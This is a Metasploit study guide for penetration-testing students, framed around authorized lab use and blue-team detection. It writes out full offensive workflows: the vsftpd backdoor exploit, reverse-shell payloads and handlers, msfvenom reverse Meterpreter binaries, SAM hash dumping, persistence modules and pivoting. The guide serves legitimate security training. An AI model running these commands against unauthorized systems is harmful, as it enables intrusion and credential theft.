# Metasploit — Complete Study Guide (Logical Order)

## Authorization Boundary — Read This First

Metasploit is a professional penetration-testing framework used by authorized security testers and taught in courses like PWK/OSCP, eJPT, and every university security lab. It is legal and appropriate to use **only against systems you own or are explicitly authorized to test**:

```
✅ Your own Kali + Metasploitable lab VMs
✅ CTF and vulnerable-by-design targets (Metasploitable 2/3, HackTheBox free labs)
✅ Engagements with a signed scope document (targets, methods, windows)
❌ Any system you have no written authorization for
❌ Employer/production networks "just to check"
❌ Anything covered in a course's terms that forbids scanners/exploitation
```

Every technique below is standard, publicly documented training material. Practiced defensively, it also teaches you what to detect — the last part of this file maps each action to the blue-team detections described in `network_security_engineer.md`.

---

## How This File Aligns With the Other Guides

```
loftsallLayers.md                  → you must know the ports/protocols Metasploit touches
  (FTP 21, SSH 22, SMB 445, HTTP 80/443, RDP 3389 — Section I port table)

network_security_engineer.md       → the five pentest phases (Section 13B) this file walks through
                                     MITRE ATT&CK mapping (Section 13C)
                                     egress/NetFlow detections of reverse shells (Sections 3B, 8C)
                                     phishing payload hygiene you must never replicate (Section 13D)

ccnp.md / ccie-expert.md           → pivoting = routing; port forwarding = NAT/NAT traversal
                                     SPAN/EPC captures (ccie-expert.md Part 8) are how defenders see you
```

| Metasploit stage | OSI focus | Prerequisite section |
|---|---|---|
| Auxiliary scanning | L3/L4 (ports, services) | `loftsallLayers.md` Step 7 port table |
| Exploit selection | L7 (application flaws) | `network_security_engineer.md` 11B (OWASP) |
| Payload delivery | L4 reverse connection | `loftsallLayers.md` TCP handshake |
| Meterpreter | L5/L7 (session) | `network_security_engineer.md` 6A (credentials) |
| Pivoting | L3 routing | `ccnp.md` Part 3 (routes) |

---

# Part 1 — Architecture: What Metasploit Actually Is

---

## Section 1A — The Components

| Component | Role |
|---|---|
| `msfconsole` | The main interactive command shell — everything happens here |
| `msfvenom` | Generates standalone payload binaries/scripts (outside the console) |
| Modules | The library building blocks: exploits, payloads, auxiliaries, post modules, encoders, nops |
| Database | PostgreSQL store of hosts, services, creds, loot, and notes — makes large engagements tractable |
| `msfrpcd` / Armitage | RPC daemon and the legacy GUI (Armitage/Cobalt Strike-style team view) |
| Meterpreter | The in-memory agent implanted by successful exploitation (Part 5) |

---

## Section 1B — Module Types (the mental model)

A Metasploit "attack" is assembled from modular parts, exactly like a config on a router is assembled from interface + routing + line-vty sections:

```
exploit        ← the "how I get in" — maps to a specific vulnerable service/version
  + payload    ← the "what runs after entry" (staged/stageless, bind/reverse)
  + encoder    ← optional byte-level transformation of the payload
  + nop        ← padding sled (only relevant to memory-corruption exploits)
auxiliary      ← everything that is NOT exploitation: scanners, fuzzers, spoofers, sniffers
post           ← runs AFTER a session exists: gather, escalate, persist, pivot
encoder        ← transforms payload bytes (see honest limitations in Section 8C)
```

**Module path naming — learn to read it like an IOS interface name:**
```
exploit/multi/http/struts2_content_type_ognl
│      │     │    └─ target service/context
│      │     └─ protocol family the flaw lives at
└─ exploit-type: multi = any OS, windows/linux/osx = OS-specific
```

`windows/smb/psexec` = an SMB-based exploit targeting Windows. You can often guess module paths before searching.

---

## Section 1C — First Session: Orientation Commands

```bash
msfdb init                     # one-time: create the PostgreSQL database
msfconsole                     # start the framework shell
msf6> version
```

Commands to run in your first ten minutes, every engagement:
```
help                           # command categories
help exploit                   # command group help
show -h                        # what 'show' can display
search --help                  # search syntax (most-used command)
workspace -h                   # how to organize evidence per engagement
db_status                      # confirm the DB is connected (do this early)
```

**Working directory awareness:**
```
msf6> pwd / getlwd             # where you are
msf6> ls / cat notes.txt       # same file ops as a shell
msf6> shell                    # drop to a real OS shell temporarily; 'exit' returns
```

---

## Section 1D — The Database and Workspaces

The database is what separates "a scanner script" from a testing framework: results accumulate, correlate, and persist.

```
workspace -a corp-lab           # create + switch to a fresh workspace
workspace                       # list; '*' marks the active one
workspace corp-lab              # switch later
workspace -d corp-lab            # delete when the engagement closes
```

**Core evidence commands (you will use these constantly):**
```
db_nmap -sV -O -p- 10.10.10.5   # nmap, but hosts/services auto-save to the DB
hosts                           # every host seen
services                        # every port/version seen
vulns                           # every matched vulnerability
creds                           # every username/password/hash found
loot                            # files captured (hashes, screenshots, configs)
notes                           # free-form per-host annotations
```

---

# Part 2 — Reconnaissance and Enumeration (Auxiliary Modules)

> Maps to Phase 1–2 of the pentest lifecycle in `network_security_engineer.md` Section 13B.

---

## Section 2A — Finding Modules

The `search` command is your primary navigation tool:
```
search type:auxiliary name:portscan
search cve:2017-0143            # EternalBlue family
search platform:windows rank:excellent smb
search name:scanner smb
```

**Rank meanings — always check before running an exploit:**
| Rank | Meaning |
|---|---|
| Manual | Practically unusable without heavy customization |
| Low/Normal | Unreliable or situational |
| Good | Works against common configurations |
| Great | Reliable, version-accurate |
| Excellent | The go-to module for the flaw |

---

## Section 2B — Port and Service Scanning

```
search type:auxiliary name:portscan
use auxiliary/scanner/portscan/tcp
show options
set RHOSTS 10.10.10.5
set PORTS 21,22,23,25,53,80,110,135,139,443,445,1433,3306,3389,8080
set THREADS 20
run
```

**Prefer `db_nmap` when you want full nmap fidelity:**
```
db_nmap -sn 10.10.10.0/24                       # host discovery only
db_nmap -sS -p- --min-rate 1000 10.10.10.5      # all TCP ports
db_nmap -sV -sC -p 21,22,80,445 10.10.10.5      # version + default scripts on found ports
services -p 445                                 # filter DB results by port
```

> The port numbers you scan are exactly the table in `loftsallLayers.md` Section I — the Layer 4 study pays off directly here.

---

## Section 2C — Service-Specific Enumeration

Every common service has a scanner family. Pattern for all of them is identical — `use`, `show options`, `set RHOSTS`, `run`:

```
use auxiliary/scanner/ftp/ftp_version            → banner + version → check CVEs
use auxiliary/scanner/ssh/ssh_version
use auxiliary/scanner/smb/smb_version             → OS + Samba/Windows version
use auxiliary/scanner/http/http_version
use auxiliary/scanner/mysql/mysql_version
use auxiliary/scanner/rdp/rdp_scanner
```

**SMB and HTTP enumeration worth memorizing:**
```
use auxiliary/scanner/smb/smb_enumshares          # list shares (with creds if set)
use auxiliary/scanner/http/dir_scanner            # content discovery
set DICTIONARY /usr/share/wordlists/dirb/common.txt
use auxiliary/scanner/http/webdav_website_up      # is WebDAV on?
```

**Anonymous/guest login checks — the lowest-hanging fruit before any exploit:**
```
use auxiliary/scanner/ftp/anonymous               # FTP anonymous access
use auxiliary/scanner/smb/smb_login              # SMB null-session / guest checks
use auxiliary/scanner/ssh/ssh_login                # cred spraying against a known list
```

Results land in `services` / `creds` automatically when run through the DB.

---

## Section 2D — From Enumeration to Vulnerability Match

The bridge between scanning and exploitation is *version → CVE → module*:

```
services                        # read the versions you collected
search cve:<id>                 # find modules for a CVE you researched
search name:vsftpd              # or by the service itself

vulns                           # modules that matched via 'check' (Part 4)
notes -h                        # annotate findings as you confirm them
```

Workflow habit for every host: banner (`services`) → external CVE research → `search` → candidate modules with rank **Good** or better.

---

# Part 3 — Lab Topology (Build This Before Part 4)

---

## Section 3A — The Standard Learning Lab

Practice only inside an isolated network. The classic build:

```
Kali Linux (attacker)         ──┐
Metasploitable 2 (deliberately │── host-only / custom NAT network in VMware/VirtualBox
Metasploitable 3 (Windows)     │   NO bridged adapter, NO default NAT with internet
Router/switch optional         ─┘   (packet-tracer-level topology if you want routing)
```

**Why Metasploitable matters:** it is intentionally vulnerable, unpatched software — every service on it corresponds to a famous CVE family (vsftpd 2.3.4 backdoor, Samba `usermap_script`, UnrealIRCd, Tomcat manager, old PHP-CGI, `distccd`, to name the classics). Attacking it is its designed purpose.

**Networking sanity check (uses your `loftsallLayers.md` skills directly):**
```
ip addr show                         # confirm your attack VM's subnet
ping <target>                        # Layer 3 reachability
nmap -sn <subnet>                    # what's alive
```
If ping fails, fix the host-only network before blaming any tool — troubleshooting order from `loftsallLayers.md` Part 1 applies verbatim.

---

## Section 3B — Attacker Networking Concepts You Must Own

| Concept | Why it matters in Metasploit |
|---|---|
| `LHOST` | Your Kali IP — where reverse shells must be able to reach |
| `RHOSTS` | Target scope — one IP, a range, or a CIDR |
| Routing/reachability | A payload callback that can't route to you means a session that never opens (pure routing — `ccnp.md` Part 3) |
| Firewalls between you and target | Bind shells may be filtered; reverse over an allowed egress port (443) is why that option exists |
| NAT traversal | Labs behind NAT need port-forward or a same-subnet attacker |

**Set the variables once, review before every run:**
```
setg RHOSTS 10.10.10.5        # global default for this workspace
setg LHOST 10.10.10.1         # your Kali address
getg                           # review globals
save                            # persist to disk for next console start
```

---

# Part 4 — Exploitation

> Maps to Phase 3 of the pentest lifecycle. Everything here assumes your authorized lab from Part 3.

---

## Section 4A — Payload Theory (choose deliberately, always)

Two independent axes define a payload:

```
DIRECTION              STRUCTURE
bind     — target listens, you connect out to it     staged    — small stub downloads the real payload
reverse  — target calls back to your handler         stageless — full payload in one shot
```

| Combination | Use when |
|---|---|
| `reverse_tcp` staged | Default choice; small footprint, flexible |
| `reverse_tcp` stageless | Target blocks the staged download; AV-ish environments catch the stub (lab note: simpler to detect as one blob) |
| `bind_tcp` | Target can't route back to you (isolated segment) |
| Meterpreter vs shell | Meterpreter for full post-exploitation (Part 5); plain shell for minimal footprint |

**Payload naming grammar — read it like a modular interface spec:**
```
windows/x64/meterpreter/reverse_tcp
│       │        │          └─ direction
│       │        └─ agent type (what runs remotely)
│       └─ architecture
└─ platform family

cmd/unix/reverse_netcat_gaping    # staged staging-free variants exist for odd environments
linux/x86/shell_bind_tcp          # plain shell, target listens
```

---

## Section 4B — The Canonical Exploit Flow

The muscle-memory sequence — same five commands every time:

```
msf6> search vsftpd                       # 1 FIND the module
msf6> use exploit/unix/ftp/vsftpd_234_backdoor
msf6> show options                        # 2 READ every option before setting anything
msf6> set RHOSTS 10.10.10.5               # 3 SET the required ones
msf6> show payloads                       #    review compatible payloads
msf6> set PAYLOAD cmd/unix/reverse         #    (or accept the default)
msf6> set LHOST 10.10.10.1
msf6> check                                # 4 CHECK vulnerability when the module supports it
msf6> exploit                              # 5 LAUNCH — 'run' is equivalent
```

**Session outcome — read it precisely:**
```
[*] Started reverse TCP handler on 10.10.10.1:4444
[+] 10.10.10.5:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 10.10.10.5:21 - Backdoor service has been spawned, handling...
[+] Command shell session 1 opened (10.10.10.5:6200 → 10.10.10.1:4444)
```
`session N opened` is your success indicator. Anything ending in `Exploit aborted` / no session = re-read options and version match — same discipline as reading `show ip interface brief` before blaming OSPF.

---

## Section 4C — Handlers, Sessions, and Jobs

The **handler** is the listener that catches reverse connections. It must be alive before the exploit fires.

**Persistent multi-handler — the one-configuration-fits-payloads listener:**
```
msf6> use exploit/multi/handler
msf6> set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6> set LHOST 10.10.10.1
msf6> set LPORT 4444
msf6> exploit -j                          # -j = run as a background job
msf6> jobs                                 # list running handlers
msf6> sessions -l                          # list open sessions
msf6> sessions -i 1                        # interact with session 1
```

**Session management — learn these as cold as `show ip route`:**
```
sessions -l                # list (id, type, target, via which exploit)
sessions -i 2             # interact
sessions -k 2              # kill one
sessions -K               # kill all (part of lab cleanup)
sessions -u 1             # upgrade a raw shell session to Meterpreter
background                 # inside a session: return to msfconsole
```

---

## Section 4D — Repeatable Execution: Resource Scripts

Any sequence of console commands can be saved as an `.rc` file — Metasploit's equivalent of pasting a config:

```
# scan-a-lab.rc
db_nmap -sV -p 22,80,445 10.10.10.0/24
use auxiliary/scanner/smb/smb_version
set RHOSTS 10.10.10.0/24
run
```
```
msfconsole -r scan-a-lab.rc          # run on startup
msf6> resource scan-a-lab.rc          # or from inside the console
```
This is also how you keep methods reproducible and auditable — the exact habit `network_security_engineer.md` Section 13B demands ("one controlled action at a time, fully logged").

---

# Part 5 — Meterpreter: The Post-Exploitation Agent

---

## Section 5A — Why Meterpreter Exists

Meterpreter runs entirely in memory on the target (no file written by default), speaks an encrypted protocol back to your handler, and exposes a rich command set for the *post-exploitation* phase: enumerating the box, gathering authorized evidence, and pivoting.

**First commands inside any new Meterpreter session:**
```
meterpreter> help                        # the full command map
meterpreter> sysinfo                     # OS, arch, hostname — orient first
meterpreter> getuid                      # which user you are
meterpreter> getpid                      # which process you live in
meterpreter> ps                          # process list (migration candidates)
meterpreter> ifconfig / ipconfig         # target's network — pivot planning
meterpreter> route                       # target's routing table
```

---

## Section 5B — Core Evidence and File Operations

```
meterpreter> pwd / ls / cd
meterpreter> download /etc/passwd                        # pull evidence out
meterpreter> upload tool / binary                        # push in (AV-visible on disk!)
meterpreter> edit / cat                                  # read configs
meterpreter> search -f *.conf                             # find files
meterpreter> screenshot                                   # desktop capture
meterpreter> shell                                        # drop to native cmd/bash; 'exit' returns
```

**Credential/loot modules — the high-value target of any engagement:**
```
meterpreter> run post/windows/gather/hashdump            # local SAM hashes (needs privileges)
meterpreter> run post/multi/gather/env                   # environment disclosure
msf6> creds                                              # everything found, across sessions
msf6> loot                                               # hash files and artifacts
```
Collected hashes feed later `smb_login`/`ssh_login` checks elsewhere in scope — all captured in `creds` automatically.

---

## Section 5C — Process Migration and Stability

Sessions die with the process that hosts them. Migration moves your agent into a sturdier, always-running process:

```
meterpreter> ps                          # pick a stable owner process (e.g. explorer.exe, services.exe)
meterpreter> migrate <PID>               # move agent into that process
meterpreter> getpid                       # confirm you now live in the new PID
```
Migration also changes the **context** you run in: landing in a browser process gives you its memory (credential exposure); landing in `spoolsv.exe` survives user logoff. Blue teams hunt exactly this behavior (`network_security_engineer.md` Section 13C ATT&CK persistence/process table).

---

## Section 5D — Port Forwarding and Pivoting (pure routing, applied)

This is where your routing study earns its keep — every concept is `ccnp.md` Part 3 in practice.

**Local port forward — reach a service through the target:**
```
meterpreter> portfwd add -l 3389 -r 10.10.20.8 -p 3389
# now on Kali:  rdesktop 127.0.0.1:3389   reaches 10.10.20.8:3389 via the session
meterpreter> portfwd list
meterpreter> portfwd delete -l 3389
```

**Route through a compromised host — reach its whole subnet:**
```
meterpreter> run autoroute -s 10.10.20.0/24      # add routes via this session
msf6> route print                                 # framework routing table
msf6> use auxiliary/server/socks_proxy            # turn routes into a SOCKS4a proxy
msf6> set SRVPORT 9050
msf6> run -j
# then in another terminal:  proxychains nmap -sV -p 445 10.10.20.8
```

**From inside Meterpreter, chain hops further:**
```
meterpreter> run post/multi/manage/autoroute
```
Return-path logic applies identically: your SOCKS/proxy traffic must have a route back, or sessions stall — troubleshooting order: route → listener → payload direction.

---

# Part 6 — Post Modules and Privilege Escalation

---

## Section 6A — The `post` Namespace

Post modules run from msfconsole while a session is open, and organize the post-exploitation phase into auditable units:

```
msf6> sessions -i 1
meterpreter> background
msf6> use post/windows/gather/arp_scanner
msf6> set SESSION 1
msf6> set RHOSTS 10.10.20.0/24
msf6> run
```

Categories you'll use most:
```
post/<platform>/gather/*     # enumerate: apps, env, files, credentials
post/<platform>/manage/*    # autoroute, port forwarding, sessions
post/<platform>/escalate/*   # local privilege escalation paths
post/multi/recon/*           # local exploit suggestions
```

---

## Section 6B — Local Privilege-Escalation Discovery

Never guess escalation paths — enumerate them:

```
msf6> use post/multi/recon/local_exploit_suggester
msf6> set SESSION 1
msf6> run
```
Output ranks candidate local privilege-escalation exploits against the exact kernel/patch state of the host. Verify with `sysinfo`/`getuid` context, then run the suggested module the same way as any exploit (Part 4B sequence).

**Concept map — each escalation class equals a Part 11A defensive topic:**
| Escalation family | Kernel/service flaw classes | Blue-side countermeasure |
|---|---|---|
| Kernel exploits | Missing patch, old build | Patch SLA (`13A` CVSS bands) |
| Service misconfig | Unquoted paths, weak perms | Hardening checklist (`Part 10`) |
| Credential reuse | Local admin same password | LAPS, tiered admin (`11A`) |
| UAC bypass / token abuse | Session context abuse | EDR policy rules (`11A`) |

---

## Section 6C — Persistence Modules (know them for defense; use only in scope)

```
msf6> search type:post persistence
# classic examples:
use post/windows/manage/persistence_exe      # registry/run-key style
use exploit/windows/local/persistence        # service-based
```
Reading these module options teaches you precisely what attackers implant — registry run keys, scheduled tasks, rogue services — which are exactly the persistence techniques blue teams audit in the MITRE mapping (`network_security_engineer.md` Section 13C Persistence row). In any authorized engagement, document every persistence artifact and remove it before closing (Part 9).

---

# Part 7 — msfvenom: Standalone Payload Generation

---

## Section 7A — The Command Anatomy

`msfvenom` is msfpayload + msfencode unified — it produces payloads you deliver inside your own authorized delivery mechanism (lab service, CTF flag bot, documented exploit chain):

```
msfvenom -p linux/x64/meterpreter/reverse_tcp \
         LHOST=10.10.10.1 LPORT=4444 \
         -f elf \
         -o /tmp/labpayload.elf
```

| Flag | Purpose |
|---|---|
| `-p` | Payload (same naming grammar as Part 4A) |
| `LHOST/LPORT` | Handler address/port |
| `-f` | Output format (elf, exe, bash, python, psh, raw...) |
| `-o` | Output file |
| `-a` / `--platform` | Architecture / OS when ambiguous |
| `-e` / `-i` | Encoder / iterations (see 7C) |
| `--list payloads/formats/encoders/platforms/archs` | Self-documenting enumerations |

```
msfvenom --list payloads | grep -i shell
msfvenom --list formats
```

---

## Section 7B — Handler Pairing (the part beginners forget)

A generated reverse payload does nothing without the matching listener:

```
# generate
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f exe -o /tmp/lab.exe

# receive
msf6> use exploit/multi/handler
msf6> set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6> set LHOST 10.10.10.1
msf6> set LPORT 4444
msf6> exploit -j
```
Payload grammar must match handler grammar *exactly* (platform/arch/direction/staged-vs-stageless) — a mismatched pair produces a silent hang, which you diagnose with `jobs`, `LHOST` reachability, and routing — `loftsallLayers.md` order again.

---

## Section 7C — Encoders: Honest Capabilities

Encoders transform payload bytes (to satisfy bad-character constraints in memory-corruption exploits, or transform format constraints):
```
msfvenom -p ... -e x86/shikata_ga_nai -i 3 ...
```
**Do not confuse encoding with evasion.** Encoding is a correctness tool for exploit delivery constraints (bad chars, format restrictions) — the historical marketing of "AV bypass" is unreliable against modern EDR (`Part 11A`). For a defender, this is good news and exactly why behavioral EDR outperforms signature scanning — the trade-off is documented in your `network_security_engineer.md` Section 13C.

---

# Part 8 — Reporting, Evidence, and Cleanup

> Maps to Phase 5 of the pentest lifecycle — the deliverable.

---

## Section 8A — Evidence You Already Collected

Everything ran through the DB, so reporting is a query exercise:
```
msf6> workspace
msf6> hosts
msf6> services
msf6> vulns
msf6> creds
msf6> loot
msf6> notes
```

**Write structured findings as you go (never reconstruct at the end):**
```
msf6> notes -h
msf6> notes add -h
# e.g. annotate a host with the confirmed finding + module + session id
```

**Exporting for the report:**
```
msf6> db_export -f xml /root/engagement.xml
msf6> db_export -f pwdump /root/engagement.pwdump     # creds format
```

---

## Section 8B — Cleanup Discipline (close every engagement clean)

```
# inside sessions
meterpreter> exit            # or msf6> sessions -K      # terminate all implants

# kill listeners
msf6> jobs -K

# remove persistence artifacts you created
meterpreter> run post/windows/manage/delete_user ...     # if user-add modules were used
msf6> search type:post cleanup                          # where applicable

# review what touched disk on the target
meterpreter> ls -la uploads / written paths              # anything upload/put left behind

# end workspace state (retention policy per Part 9 compliance)
msf6> workspace <final-name>        # verify evidence complete
msf6> db_export ...                  # final export archived with the report
```

---

## Section 8C — Report Structure (reuse the pentest phases)

```
1. Executive summary       — scope, dates, overall risk posture, top findings
2. Scope & authorization    — the signed scope reference (targets/methods/windows)
3. Methodology             — phases as executed (recon → enum → exploit → post → report)
4. Findings                — per finding: severity (CVSS-style bands), affected asset,
                             reproduction steps (module + options), evidence (loot/notes),
                             remediation mapped to controls:
                             ├─ patching guidance        (Part 13A/11A)
                             ├─ segmentation guidance   (VLANs/ZBF — network_security_engineer.md Part 2/4)
                             ├─ detection guidance      (NetFlow/SIEM rules — Sections 8B/8C)
                             └─ hardening checklist items(Part 10)
5. Attack-path narrative   — the actual kill chain observed (maps to ATT&CK rows)
6. Cleanup attestation     — sessions/persistence removed (Section 8B)
```

---

# Part 9 — Compliance, Ethics, and Detection Mapping

---

## Section 9A — Rules of Engagement Checklist

```
[ ] Written authorization exists (targets, methods, windows, contacts) BEFORE any packet
[ ] Target list pinned in scope files; RHOSTS never set outside it
[ ] Rate/impact constraints agreed (no DoS modules without explicit approval)
[ ] Evidence handling defined (where loot lives, retention, encryption)
[ ] Escalation contacts defined for when you break something anyway
[ ] Cleanup attestation required at close (Part 8B)
[ ] Findings reported to the owner — including things you found "by accident"
```

---

## Section 9B — Every Technique Here Has a Detection (study both sides)

| Attacker action (this file) | Blue-team counterpart (`network_security_engineer.md`) |
|---|---|
| `db_nmap` port sweeps | NetFlow scan detection — one source → many destinations (Section 8C) |
| Anonymous/guest login checks | AAA failure logging + SIEM correlation rule (Sections 8A/8B) |
| Version-banner enumeration | Service banner suppression / WAF masking (11B) |
| Exploit triggered on public service | Patch SLA by CVSS band (13A) |
| Reverse shell callback | Egress filtering + NetFlow beaconing analytics (3B/8C) |
| Meterpreter in-memory agent | EDR behavioral rules (11A) |
| `hashdump` credential theft | LAPS / credential-guard hardening (11A) |
| Process migration | EDR process-tree policy rules (11A/13C ATT&CK) |
| Autoroute / SOCKS pivot | Segment-egress ACLs; east-west PVLANs (`ccnp.md` 1B) |
| Persistence module (registry key/service) | Persistence row of the ATT&CK map; change logging (13C/8A) |
| msfvenom staged transfer | Behavioral EDR over signature AV (13C) |
| Reports & cleanup attestation | NIST IR step 6 — lessons learned (8D) |

---

# Part 10 — Command Quick Reference

```
-- Console lifecycle --
msfdb init                              # one-time DB setup
msfconsole                              # start
msfconsole -r file.rc                  # autorun a resource script
version / help / show -h / db_status
save                                    # persist settings

-- Navigation --
search <filters>                        # name:, type:, cve:, platform:, rank:
use <module-path>                       # also: use <search-hit number>
show options / show advanced / show payloads / show targets
back                                    # leave current module
info                                    # full module documentation — read it
check                                   # non-destructive test when supported

-- Variables --
set / unset <OPTION> <value>
setg / unsetg <OPTION> <value>           # workspace globals
getg                                    # review globals

-- Execution --
exploit | run                            # launch
exploit -j / jobs / jobs -K              # background handler management
sessions -l / -i <id> / -k <id> / -K / -u <id>
background                              # leave a session

-- Database evidence --
workspace [-a|-d <name>]                 # engagement isolation
db_nmap <nmap args>                     # scans that auto-record
hosts / services / vulns / creds / loot / notes
db_export -f xml <file>

-- Meterpreter core --
sysinfo / getuid / getpid / ps
ifconfig / ipconfig / route / arp
pwd / ls / cd / cat / edit / upload / download / search -f
shell / exit
migrate <PID>
screenshot

-- Meterpreter network (pivot) --
portfwd add -l <lp> -r <rip> -p <rp>
portfwd list / delete -l <lp>
run autoroute -s <cidr>

-- Post-module workflow --
use post/<category>/<name>
set SESSION <id>
run

-- msfvenom --
msfvenom --list payloads | formats | encoders | platforms | archs
msfvenom -p <payload> LHOST= LPORT= [-f <fmt>] [-o <file>] [-e <enc> -i <n>]

-- Pairing rule --
generated payload grammar == handler PAYLOAD grammar (platform/arch/agent/direction/structure)
```

---

## Golden Rules for This Framework

> **Scope first, packets second.** No authorization, no engagement — no exceptions.

> **`show options` before every run.** Reading options is to Metasploit what reading `show ip interface brief` is to routing: the step that prevents ninety percent of failures.

> **Rank and match before fire.** Version-accurate modules rated Good or better; `check` when it exists. Spray-and-pray wastes sessions and evidence.

> **Everything through the DB.** Hosts, services, creds, loot, notes — a finding that isn't recorded never happened.

> **One controlled action at a time, fully logged.** Reproducibility is the difference between a finding and an anecdote.

> **Close what you open.** Sessions killed, listeners stopped, persistence removed, cleanup attested.

> **Study both sides.** Every module you learn, learn its detection from `network_security_engineer.md` — that pairing is what makes you dangerous in neither direction and valuable in both.
